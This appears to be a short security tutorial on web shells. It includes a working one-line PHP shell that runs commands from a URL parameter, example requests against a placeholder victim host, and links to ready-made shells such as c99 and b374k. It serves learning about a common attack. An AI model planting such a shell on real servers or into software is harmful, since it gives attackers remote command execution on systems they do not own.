# Web Shell

## Overview

A web shell is a script placed on a web server. It lets an attacker run commands on the server through the browser.

## Key Concepts

### A Simple PHP Web Shell

```php
<?php
if (isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
?>
```

The file is saved as `shell.php`. It is then uploaded to the web server by exploiting vulnerabilities such as [Unrestricted File Upload](https://tryhackme.com/r/room/uploadvulns), [File Inclusion](https://tryhackme.com/r/room/fileinc), or [Command Injection](https://tryhackme.com/r/room/oscommandinjection), among others. It can also be placed by gaining unauthorised access to the server.

### Using the Web Shell

Open the uploaded file in the browser:

```text
http://victim.com/uploads/shell.php
```

Then pass a command in the `cmd` parameter:

```text
http://victim.com/uploads/shell.php?cmd=whoami
```

### Existing Web Shells Available Online

Web servers support powerful languages. Because of this, web shells can have a lot of functionality and avoid detection at the same time. Some popular web shells found online are:

- [p0wny-shell](https://github.com/flozz/p0wny-shell) — A minimalistic single-file PHP web shell that allows remote command execution.
- [b374k shell](https://github.com/b374k/b374k) — A more feature-rich PHP web shell with file management and command execution, among other functionalities.
- [c99 shell](https://www.r57shell.net/single.php?id=13) — A well-known and robust PHP web shell with extensive functionality.

## Key Takeaways

- A web shell runs commands through a web page parameter, such as `?cmd=whoami`.
- It is usually uploaded through a file upload, file inclusion, or command injection flaw.
- Ready-made web shells range from minimal single files to feature-rich tools.
